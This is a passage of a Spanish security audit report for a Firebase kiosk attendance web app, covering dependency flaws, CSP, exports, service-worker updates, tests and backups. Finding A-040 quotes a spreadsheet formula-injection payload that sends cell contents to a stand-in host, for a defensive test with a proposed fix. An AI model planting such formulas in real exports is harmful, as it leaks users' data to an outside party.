funciona; los fallos solo se registran. `VITE_APP_CHECK_MODE` no cambia el
cliente: el *enforcement* se hace en la consola. **Sin hallazgos.**


---

### Área 5 — Seguridad de la aplicación web

| ID | Sev. | Hallazgo | Estado |
|---|---|---|---|
| A-013 | P1 | `npm audit --omit=dev`: **1 crítica (jsPDF) y 7 altas** (jsPDF, SheetJS, DOMPurify 2.5.9 transitivo, `@grpc/grpc-js`). | VERIFICADO (comando) |
| A-014 | P1 | La CSP documentada en `docs/SEGURIDAD.md` §5 no coincide con la de `firebase.json`. | VERIFICADO |
| A-040 | P2 | Inyección de fórmulas en CSV y Excel. | VERIFICADO (pruebas) |
| A-041 | P3 | Contenido de los QR: se valida el patrón antes de usarlo; falta un mensaje específico. | VERIFICADO (código) |
| A-042 | P2 | Datos personales en `localStorage` y en la caché de Firestore del dispositivo. | VERIFICADO (código) |

#### A-013 · Dependencias (P1) — VERIFICADO

`npm audit --omit=dev`:

| Paquete | Sev. | Versiones afectadas | Corrección | Uso en la app |
|---|---|---|---|---|
| `jspdf` | **crítica** | ≤ 4.2.0 | 4.2.1 (cambio mayor) | PDF de reportes (`js/export.js`) |
| `jspdf-autotable` | alta | 2.3.3–3.8.4 | 5.0.9 (mayor; depende de jsPDF 4) | tablas del PDF |
| `xlsx` (SheetJS) | alta | **todas** las de npm | **sin corrección en npm** | Excel de reportes |
| `dompurify` | alta | ≤ 3.4.16 | 3.4.17+ | **transitiva** de jsPDF; la app no la usa |
| `@grpc/grpc-js` | alta | ≤ 1.13.5 | 1.13.6+ | transitiva de `firebase` |

`npm outdated`: `firebase` 11.10 → 13.2 (mayor), `jspdf` 2.5.2 → 4.2.1,
`jspdf-autotable` 3.8.4 → 5.0.9, `html5-qrcode` **sin actualización desde 2023**
(2.3.8), `vite` 6.4.5 → 8.3.7, `vitest` 2.1.9 → 5.1.0,
`@firebase/rules-unit-testing` 2.0.7 → 6.0.0.

**Impacto real:** las vulnerabilidades de jsPDF (inyección de PDF, ReDoS, LFI)
exigen que el atacante controle el contenido exportado (posible con un cargo o
nombre manipulado, A-020). Riesgo acotado al administrador que exporta. `xlsx`
sin parche en npm es el caso más incómodo.

**Licencias:** todas permisivas (Apache-2.0, MIT, MPL-2.0/Apache-2.0).
`package-lock.json` **está versionado**; las versiones usan `^` (rango, no
fijadas). **Solución:** fijar versiones exactas en producción, renovar
jsPDF/autotable y evaluar la distribución oficial de SheetJS o exportar CSV sin
`xlsx`. **Esfuerzo:** 2–4 d.

#### A-014 · CSP frente a dependencias en tiempo de ejecución (P1) — VERIFICADO

`firebase.json:12` publica `script-src 'self'`, `frame-src 'none'` y
`connect-src` con cuatro hosts. `docs/SEGURIDAD.md:160-173` afirma que
`https://apis.google.com` está en `script-src` y
`https://asistenciabecarioshepa.firebaseapp.com` en `frame-src`: **la
documentación describe otra CSP**. Hoy la carga del iframe de Google se evita
porque `js/firebase.js:86-130` usa `initializeAuth` sin
`popupRedirectResolver`. Si alguien «arregla» `firebase.json` siguiendo el
documento, abre `script-src` a un tercero. **Solución:** corregir §5 (o
verificar en producción con `curl -I`). **Esfuerzo:** 1 h.

#### A-040 · Inyección de fórmulas en exportaciones (P2) — VERIFICADO (pruebas)

**Dónde:** `js/export.js:22-37` (`toRows`), `:40-48` (xlsx), `:51-71` (PDF),
`js/offline/ledger.js:126-144` (`rejectedToCsv`).
**Prueba:** `tests/auditoria/areas5-exportaciones.test.js`.

**Escenario:** un permiso con motivo `=HYPERLINK("http://malo/?d="&A1,"abrir")`
o un código `+SUM(1+1)`. Al abrir el Excel, la celda se evalúa (`=`, `+`, `-`,
`@` y tabulador al inicio). **Solución:** `sanitizeCell(value)` que anteponga
`'` cuando `/^[=+\-@\t\r]/`, aplicada en `toRows` y `rejectedToCsv`, y forzar
celdas de texto en SheetJS. **Esfuerzo:** 4 h.

#### A-041 · Contenido de los QR (P3) — VERIFICADO (código)

El lector (`html5-qrcode`) entrega el texto a `validarCodigo()`
(`js/asistencia.js:139-190`), que lo normaliza y aplica
`^[A-Z0-9][A-Z0-9-]{1,19}$` (`js/utils/id.js:7-24`). Una URL, un texto largo o
caracteres de control se **rechazan**; el QR se usa como clave de búsqueda, no
como URL ni HTML. **Sin hallazgo de ejecución.** Mejora: mensaje específico
(«Este QR no es un código HEPA»). **Esfuerzo:** 2 h.

#### A-042 · Datos personales en el dispositivo (P2) — VERIFICADO (código)

- `hepa.kioskIndex` guarda `{code, nombre corto, active}` de **todo** el
  personal en `localStorage`, sin caducidad y sin borrarse al desvincular
  (A-008).
- La caché de Firestore (IndexedDB) contiene las fichas leídas con nombre
  completo y cargo.
- El precache del service worker guarda `index.html` estático: **no** contiene
  nombres.
- `console.log` con datos personales: **ninguno** (solo avisos de PWA/App Check).

**Solución:** lo estructural se resuelve con el directorio mínimo (A-001);
además, caducar el índice a 30 días y borrarlo al desvincular. **Esfuerzo:** 4 h.

#### Resto del área 5 — qué se comprobó (sin hallazgos)

- **`innerHTML`/`insertAdjacentHTML`/`eval`/`new Function`/`setAttribute` con
  datos:** 25 usos; todos los que reciben datos del usuario pasan por
  `escapeHtml()` (`js/utils/dom.js:7-14`). Revisados uno a uno los de
  `js/ui/render.js`, `js/views/admin.js`, `js/views/registros.js`.
- **Atributos `on*`:** ninguno en `index.html`.
- **Secretos en git:** `git ls-files` solo incluye `.env.example`;
  `git log -p -S 'AIza'` encuentra la clave **pública** del SDK (histórico, hoy en
  `.env.local`), correos de **ejemplo** (`admin@hepa.mx`) y el nombre del
  proyecto. **No hay claves privadas, tokens ni correos personales.**


---

### Área 6 — PWA, rendimiento y robustez en uso prolongado

| ID | Sev. | Hallazgo | Estado |
|---|---|---|---|
| A-043 | P2 | Actualización del service worker: el aviso nunca se aplica solo; con un registro a medias o desde el panel no se aplica nunca. Precarga de 2,6 MB. | VERIFICADO (código) |
| A-044 | P3 | No existe pantalla de diagnóstico para soporte. | SUPUESTO (no implementada) |
| A-045 | P3 | No hay prueba de resistencia (heap, listeners) ni de volumen (5000 registros / 200 personas). | SUPUESTO |

#### A-043 · Flujo de actualización del service worker (P2) — VERIFICADO (código)

**Dónde:** `vite.config.js:48-85` (`registerType: 'prompt'`,
`injectRegister: false`, `skipWaiting: false`, `clientsClaim: false`,
`maximumFileSizeToCacheInBytes: 5 MB`), `js/pwa/register-sw.js:38-56`
(`applyUpdate`, `retryPendingUpdate`), `js/views/kiosco.js:773-789`
(`canApplyUpdate` exigido solo en el kiosco), `js/main.js:408-413` (aviso).

**Comportamiento real**
1. Llega una versión nueva: el SW queda «esperando» y aparece el aviso
   (`#version-banner`). **Nada se aplica sin pulsar «Actualizar».**
2. `setUpdateGuard(canApplyUpdate)` solo se instala en `initKiosco()`; si el
   administrador está en el panel (`view.face` no existe allí, la vista del
   kiosco está oculta pero el estado sigue en `'actions'`), el botón
   «Actualizar» sí aplica y **recarga la página**: un formulario a medias se
   pierde (no hay borrador ni aviso).
3. `retryPendingUpdate()` existe pero **nadie lo llama**: si el usuario pulsa
   «Actualizar» con un registro en curso, `waitingForIdle = true` y el aviso se
   queda para siempre.
4. Precarga: 30 archivos, **2,68 MB** (dos copias de chunks de Firebase, `xlsx`
   419 KB, `jspdf` 350 KB, `html2canvas` 198 KB, `html5-qrcode` 366 KB). El
   tope de 5 MB por archivo deja todo dentro.
5. Navegación a rutas profundas sin red: `navigateFallback: 'index.html'` y
   `base: './'`; con `dist/index.html` en caché, una URL profunda cae en
   `index.html` del precache. **Sin hallazgo** (no hay rutas reales: solo un
   hash de vista).
6. `index.html` se precachea (revisión por hash): una versión nueva con
   `index.html` cambiado sí se detecta, pero **una pestaña vieja seguirá
   sirviendo el HTML viejo hasta cerrar todas** (`clientsClaim: false`).

**Solución propuesta:** pedir confirmación si hay formulario con datos, llamar
a `retryPendingUpdate()` al volver al kiosco y mostrar en el aviso la versión
nueva. **Esfuerzo:** 0,5 d.

#### A-044 · Pantalla de diagnóstico para soporte (P3) — SUPUESTO (no existe)

**Búsqueda:** no hay vista ni panel de diagnóstico (`grep` de
`diagnóstico`/`version` en `js/views/`: solo el banner). **Propuesta de
diseño** (solo admin, sin datos personales):

| Campo | Origen | Ejemplo |
|---|---|---|
| Versión de la app | `package.json` inyectado en build (`__APP_VERSION__`) | `1.0.0 (2026-11-10)` |
| Entorno / proyecto | `EXPECTED_PROJECT_ID` + `USE_EMULATORS` (`js/config.js`) | `asistenciabecarioshepa` / producción |
| Estado de red | `navigator.onLine` + último `onSnapshot` con `fromCache` | «En línea · última lectura del servidor 08:12» |
| Versión del service worker | `registration.waiting/active` (`virtual:pwa-register`) | «activa v3 · esperando v4» |
| Pendientes / rechazados | `queueSummary()` (`js/offline/sync.js`) | «2 pendientes · 0 rechazados» |
| Hora del dispositivo vs servidor | `settings/server_time` (nuevo) − `Date.now()` | «+38 s de desfase» |
| Cámara seleccionada | `getSavedCameraId()` + `label` de `listCameras()` | «Integrated Camera» |
| Último sincronizado | marca local al `markSynced` | «08:12:41» |
| Uso de almacenamiento | `storageEstimate()` (ya existe) | «38 MB de 2 GB» |

**Nunca** mostrar nombre, código ni registros. Exportable en texto para soporte.
**Esfuerzo:** 1–2 d.

#### A-045 · Prueba de resistencia y volumen (P3) — SUPUESTO (no existen)

**Búsqueda:** no hay prueba de resistencia ni de volumen (`tests/` no tiene
ninguna; `tools/lighthouse-*` mide una sola carga). El render del panel es
`innerHTML` de **todos** los registros (`js/views/admin.js:134-137`), sin
virtualización: con 1000 filas cada `onSnapshot` reconstruye la lista completa y
`permitsTextFor()` recorre permisos por fila (O(n·m)).

**Propuesta:**
1. **Resistencia (Playwright + emulador, 30–60 min):** bucle con registros,
   cambios de vista y `context.setOffline(true/false)`; medir
   `performance.memory.usedJSHeapSize` y contar listeners con
   `getEventListeners` (CDP) cada minuto; fallar si el heap crece más de 20 % o
   si los listeners aumentan de forma monótona.
2. **Volumen:** sembrar 5000 registros y 200 personas en el emulador y medir
   tiempo de filtro, exportación y heap.
**Esfuerzo:** 2–3 d (incluye `npm run test:e2e`, A-047).


---

### Área 7 — Calidad del código y documentación

| ID | Sev. | Hallazgo | Estado |
|---|---|---|---|
| A-009 | P2 | `npm test` falla en `tests/entornos.test.js:110` por el estado no confirmado de los índices. | VERIFICADO (comando) |
| A-031 | P2 | `tests/rules/asistencias.test.js` tiene una prueba **intermitente** («rechaza si ts no es el del servidor»). | VERIFICADO (reproducido) |
| A-047 | P3 | No hay `npm run lint` ni `test:e2e`. | VERIFICADO (package.json) |
| A-018 | P1 | `README.md` afirma que hay restauración y no la había (hoy sí existe la propuesta en `scripts/restore-import.mjs`). | VERIFICADO |
| A-045b | P3 | `docs/DESPLIEGUE.md` §1.3 describe 7 índices que ya no están en el archivo. | VERIFICADO |

#### A-009 · `npm test` en rojo de origen (P2) — VERIFICADO

Salida real (dos ejecuciones):

```
× guard-deploy > detecta señales de emulador en el artefacto y aborta
  Expected: "no es apto para producción"
  Received: "⛔ Despliegue bloqueado por problemas de configuración:
             · firestore.indexes.json tiene 4 índices; se esperan al menos 7.
             · firestore.indexes.json cambió respecto al hash aprobado…"
Tests  1 failed | 107 passed (108)
```

La prueba simula un `dist` contaminado y espera el aviso del guard; el guard
aborta **antes** por integridad. **No se tocó** (decisión A-002).
**Solución:** resolver A-002 y ordenar las comprobaciones del guard.
**Esfuerzo:** incluido en A-002.

#### A-031 · Prueba intermitente de auditoría (P2) — VERIFICADO (reproducido)

Durante la auditoría, `npm run audit:rules` falló **una vez** en:
`tests/rules/asistencias.test.js:373-383` → *auditoría (audit_log) > rechaza si
ts no es el del servidor* con «Expected request to fail, but it succeeded».
En dos ejecuciones posteriores de `npm run test:rules` pasó.

**Causa:** la prueba usa `ts: new Date()`; si el `Date` del cliente cae en el
**mismo milisegundo** que `request.time` del emulador, la regla
`isServerTimestamp` (`firestore.rules:239`) se cumple y la escritura se acepta.
Es azar, no un agujero de seguridad (en producción `serverTimestamp()` siempre
coincide, `new Date()` casi nunca).
**Prueba que lo documenta:** `tests/auditoria/areas7-intermitencia.test.js`
(*A-031 · demuestra fallo conocido…*) y (`con serverTimestamp() es
determinista*).
**Solución:** en la prueba original usar `Timestamp.fromMillis(0)` o
`Date.now() - 60_000`; o `new Timestamp(0, 1)`. **Esfuerzo:** 5 min.

#### A-047 · Lint y E2E (P3) — VERIFICADO (no existen)

`package.json` no tiene `lint` ni `test:e2e`; no hay `eslint.config.js` ni
`playwright.config.js`, y `eslint`/`@playwright/test` no están en
`devDependencies`. **Propuesta:**
- `npm i -D eslint @eslint/js globals eslint-plugin-no-unsanitized
  eslint-plugin-security` y un `eslint.config.js` plano con
  `no-eval`, `no-implied-eval`, `no-new-func`, `no-unsanitized/*` y
  `security/detect-*`; `npm run lint` y `lint` dentro de `test:all`.
  **Avisos actuales: desconocidos** (sin ESLint instalado no se puede contar;
  no se inventa).
- `@playwright/test` + `playwright.config.js` con `webServer` =
  `npm run tablet` (ya arranca emuladores + build) y 6 flujos: configurar
  dispositivo, check manual, check offline→online, anular con motivo, exportar
  Excel, y actualización de versión. **Esfuerzo:** 2 d.

#### A-018 · README: restauración (P1) — VERIFICADO

`README.md` §9 decía «Los archivos JSON permiten reconstruir las colecciones»
**sin ningún script**; hoy existe `scripts/restore-import.mjs` (probado con
ida y vuelta, ver área 8). **Solución para el commit del área 7:** sustituir el
texto por el procedimiento real. **Esfuerzo:** 1 h.

#### A-045b · DESPLIEGUE: índices (P3) — VERIFICADO

`docs/DESPLIEGUE.md` §1.3 lista siete índices («`permisos` `fecha` DESC»,
«`incapacidades` `inicio` DESC», «`audit_log` `ts` DESC») que **ya no están** en
`firestore.indexes.json`. **Solución:** reescribir la tabla al conjunto que se
apruebe en A-002. **Esfuerzo:** 30 min.

#### Resto del área 7 — qué se comprobó (sin hallazgos relevantes)

- **`TODO`/`FIXME`:** `Select-String -Pattern 'TODO|FIXME|XXX' js` → **0**
  comentarios pendientes (las 14 coincidencias son la palabra «todo» en
  comentarios en español).
- **`catch` vacíos:** 6 localizados (`js/utils/audit.js:25`, `js/firebase.js:191`,
  `js/repository.js:189`, `js/pwa/camera.js:233`, `js/ui/confirm.js` y
  `js/views/login.js:67`); todos con comentario e intención clara. **Sin
  hallazgo** (el riesgo está en A-015: no hay último recurso).
- **Código duplicado / constantes mágicas:** `colorFromString`
  (`js/utils/id.js:52-61`) y `avatarColorClass` (`js/ui/render.js:28-36`) son el
  mismo algoritmo; `MAX_ROWS = 1000` aparece dos veces
  (`js/repository.js:89` y `:273`). **P3**, incluido en el commit del área 7.
- **Dependencias sin usar:** `html5-qrcode` se usa, `qrcode` se usa, `xlsx`,
  `jspdf`, `jspdf-autotable` se usan. `html2canvas` aparece en `dist/` como
  dependencia de jsPDF (no se importa directamente). **Sin hallazgos.**


---

### Área 8 — Operación, respaldos y continuidad

| ID | Sev. | Hallazgo | Estado |
|---|---|---|---|
| A-030 | P2 | No existía restauración; hoy hay `scripts/restore-import.mjs` con **dry-run por defecto**, probado con ida y vuelta contra el emulador. | VERIFICADO (prueba) |
| A-046 | P2 | No hay rutina de respaldo programada ni comprobación posterior. | SUPUESTO |
| A-050 | P2 | No hay alertas de presupuesto/cuota ni señales vigiladas. | SUPUESTO |
| A-051 | P3 | Faltan procedimientos escritos: tablet perdida, empleado que sale, rotación de contraseña, sitio caído. | SUPUESTO |

#### A-030 · Restauración e ida y vuelta (P2) — VERIFICADO (prueba)

**Antes:** `scripts/backup-export.mjs` exportaba, pero **no existía ningún
script de restauración**; el README solo decía «se reconstruyen con el Admin
SDK».

**Ahora (propuesta probada, `scripts/restore-import.mjs`):**
- **Dry-run por defecto**: sin `--confirmo-restaurar` solo informa el plan por
  ruta y no escribe nada.
- Reconstruye **subcolecciones** (`employees/HEPA-101/permisos`,
  `/incapacidades`) con la clave `subcollections` del respaldo.
- Devuelve `{ "__type": "timestamp", "value": ISO }` a `Timestamp`.
- `--verificar` compara el respaldo con la base campo a campo.
- Salvaguardas: exige `FIRESTORE_EMULATOR_HOST` con proyecto `demo-*`; en un
  proyecto real exige `--confirmo-restaurar --confirmo-produccion`.

**Prueba:** `tests/auditoria/areas8-respaldo.test.js` (4 pruebas). Ejecución
real: **backup 19 documentos → borrar (0) → restaurar 19 → 19 idénticos**.

**Rutina propuesta:** respaldo semanal programado (Programador de tareas:
`node scripts/backup-export.mjs --confirmo-respaldo-de-produccion --out
D:\respaldos`) y **restauración de comprobación mensual** en el emulador. Un
vigilante puede alertar si `manifest.json.totalDocuments` cae más del 5 %
respecto a la semana anterior.

**Esfuerzo aplicado:** script 2 h + pruebas 1 h (ya hechos). Falta tu
aprobación para usarlo en producción.

#### A-046 · Respaldo programado (P2) — SUPUESTO

No hay tarea programada ni CI (`.github/` no existe). **Solución:** tarea
semanal + comprobación mensual de restauración + alerta de conteo.
**Esfuerzo:** 2 h.

#### A-050 · Alertas y señales (P2) — SUPUESTO

No hay monitorización; los rechazos viven solo en el `localStorage` de cada
tablet (`hepa.pendingLogs`). Qué debería vigilar el responsable:

| Señal | Dónde | Umbral sugerido |
|---|---|---|
| Errores de reglas (`permission-denied`) | Cloud Logging (Firestore) | > 10 en 10 min |
| Picos de lecturas / escrituras | Firestore → Uso, presupuesto Cloud | > 2× la media diaria |
| Dispositivos sin sincronizar | panel por tablet (A-044) | > 24 h con pendientes |
| Documentos rechazados | panel (`renderQueue`) | > 0 al final del día |
| Cuota | presupuesto 50/90/100 % (ya documentado en SEGURIDAD §8.8) | — |

**Esfuerzo:** 1 d (vista) + configuración en la consola.

#### A-051 · Continuidad operativa (P3) — SUPUESTO

- **Tablet perdida:** deshabilitar la cuenta **no** borra los datos locales ni el
  índice; no hay «desvincular en remoto». Falta documentarlo (A-008).
- **Empleado que sale:** desactivar conserva historial; eliminar borra
  subcolecciones (`docs/SEGURIDAD.md:195-207`). Falta en el README y el
  procedimiento con su QR impreso.
- **Rotar la contraseña del kiosco:** `scripts/set-claims.mjs` no cambia
  contraseñas; hay que hacerlo en la consola y **reconfigurar la tablet**.
- **Sitio caído / cuota agotada:** el kiosco sigue registrando sin conexión, pero
  en línea el mensaje engaña (A-027).

**Esfuerzo:** 0,5 d de documentación.


---

## 4. Qué NO se pudo verificar (y por qué)

| Punto pedido | Estado | Motivo |
|---|---|---|
| Cifras reales de cuota Spark/Blaze y facturación | SUPUESTO | Requiere la consola del proyecto real; no se consultó nada en producción. |
| App Check en «monitor» con métricas reales | SUPUESTO | Sin clave de reCAPTCHA en este entorno y sin acceso a la consola. |
| `authorized domains`, restricción de API key, política de contraseñas, protección de enumeración de correos | SUPUESTO | Configuración de la consola de Firebase/GCP. |
| Pruebas en tablet real (girar la pantalla, doble toque físico, cámara, modo privado, pantalla apagada) | SUPUESTO | No hay dispositivo conectado en este equipo. |
| Service worker en producción (actualización real, reapertura tras reiniciar el equipo, precache servido por Hosting) | SUPUESTO | Se revisó el código y `dist/sw.js`; servir `dist/` no equivale a Hosting. |
| Bundle de producción sin señales de emulador | SUPUESTO | El `dist/` actual declara la configuración con valores en línea; no se ejecutó un `npm run build` real (y `npm test` ya marca que el artefacto actual no es apto). |
| Resistencia de 30–60 min midiendo heap y listeners | SUPUESTO | Requiere Playwright + navegador; se propone en A-045 (no hay `npm run test:e2e`). |
| Rendimiento con 5000 registros / 200 personas | SUPUESTO | Mismo motivo; además el panel limita a 1000 (A-025). |
| Lighthouse y violaciones de CSP en navegador | SUPUESTO | No se sirvió la app en condiciones de producción en este estado. |
| Nº de avisos de ESLint | SUPUESTO | No hay ESLint instalado; no se inventa un número. |
| Restauración de un respaldo **real** de producción | SUPUESTO por diseño | Solo se probó contra el emulador (regla de la fase). |
| Borrado en cascada con >500 documentos o documentos «fantasma» | SUPUESTO | No se reprodujo el caso (A-028). |
| Cobertura `ruleCoverage` acumulada | VERIFICADO con limitación | El emulador recarga las reglas al cargarlas (la sesión arranca con 201 nodos) y no hay endpoint para reiniciar el reporte; ver `docs/auditoria-cobertura.md`. |

---

## 5. Preguntas que necesitan tu decisión

1. **Índices (A-002):** ¿se **confirman** los 4 índices actuales (y se ajusta
   `EXPECTED_INDEXES`/manifiesto), o se **restauran los 7** del commit
   `5ce3166`? Si el panel pasa a filtrar en Firestore (A-025), hará falta al
   menos `dayKey + clientTs`.
2. **Límite de escritura (A-011):** ¿se acepta el documento «slot» por persona,
   acción y día (cambia el modelo y requiere migración), o se implanta Cloud
   Functions (plan Blaze)?
3. **Directorio del kiosco (A-001):** ¿migramos a `kiosk_directory/{code}` con
   nombre corto y estado (el kiosco deja de ver el cargo), o solo se activa App
   Check en «Aplicar»?
4. **Códigos de persona (A-007):** ¿se bloquea el cambio de código al editar
   (rápido), o se implementa la migración completa con copia de
   subcolecciones?
5. **Alfabeto de nombres y cargos (A-020):** ¿qué caracteres se aceptan
   (acentos, apóstrofes, guiones, `&`)? El diff propuesto depende de ello.
6. **Dependencias (A-013):** ¿se actualiza jsPDF a 4.x (cambio mayor) y se
   asume el riesgo de SheetJS sin parche, o se sustituye la exportación de Excel
   por CSV?
7. **Cierre por inactividad (A-004):** ¿cuántos minutos en el panel?
8. **Prueba flaky (A-031):** ¿autorizas corregir
   `tests/rules/asistencias.test.js:381` (`ts: new Date()` → valor fijo)? Hoy
   es lo único que puede hacer fallar `npm run test:rules` de forma aleatoria.
9. **`dist/` y `.firebase/hosting.*.cache`:** ¿los regeneramos con
   `npm run build` antes de cualquier despliegue? (el artefacto actual no pasa
   el guard).

---

## 6. Entregables de esta fase

| Archivo | Qué es |
|---|---|
| `docs/AUDITORIA.md` | Este informe. |
| `docs/auditoria-cobertura.md` | Reporte de `ruleCoverage` y ramas cerradas. |
| `tests/auditoria/helpers.js` | Entorno de reglas propio (proyecto `demo-hepa`, emulador). |
| `tests/auditoria/areas1-reglas.test.js` | 49 pruebas de atacante; incluye las marcadas «demuestra fallo conocido». |
| `tests/auditoria/areas5-exportaciones.test.js` | Inyección de fórmulas en CSV/Excel (A-040). |
| `tests/auditoria/areas7-intermitencia.test.js` | Causa de la prueba flaky (A-031). |
| `tests/auditoria/areas8-respaldo.test.js` | Respaldo → borrado → restauración → comparación (A-030). |
| `tests/auditoria/lib/cobertura.mjs` | Lector de `ruleCoverage` del emulador. |
| `tests/auditoria/lib/fixture-emulador.mjs` | Datos de prueba y borrado del emulador. |
| `tests/auditoria/lib/respaldo-emulador.mjs` | Atajo `npm run backup:audit`. |
| `scripts/restore-import.mjs` | Restauración con dry-run por defecto y `--verificar`. |
| `vitest.auditoria.config.js` | Configuración de la suite de auditoría. |

**Comandos**

```bash
npm test            # suite normal (hoy: 107/108; ver A-009)
npm run test:rules  # reglas contra el emulador (90 pruebas)
npm run audit:rules # TODAS las pruebas + tests/auditoria (215 pruebas, verde)
npm run audit:coverage
npm run backup:audit
npm run restore -- --project demo-hepa --from respaldos-auditoria/<fecha>
```

**Commits de esta fase (uno por área):** área 1 (reglas + cobertura), áreas 8
y 7 (restauración y prueba flaky) y área 5 (exportaciones). El resto de áreas
no tiene pruebas nuevas: sus hallazgos son de lectura de código o de consola y
se documentan aquí.

**Sin cambios en:** `js/**`, `firestore.rules`, `storage.rules`,
`firebase.json`, `firestore.indexes.json`, `integrity.manifest.json` (el
`M firestore.indexes.json` que verás en `git status` ya estaba antes de
empezar).

---

## 7. Esperando tu aprobación

No se ha corregido ningún hallazgo. Cuando respondas a las preguntas de la
sección 5, propongo entregar las correcciones en este orden y un commit por
área: **(1) A-011 y A-002** (P0, sin tocar la interfaz), **(2) A-003** (solo
documentación), **(3) A-004, A-005, A-017**, **(4) A-006, A-007, A-012**,
**(5) A-013, A-014**, **(6) A-020…A-023** y **(7) A-040**.

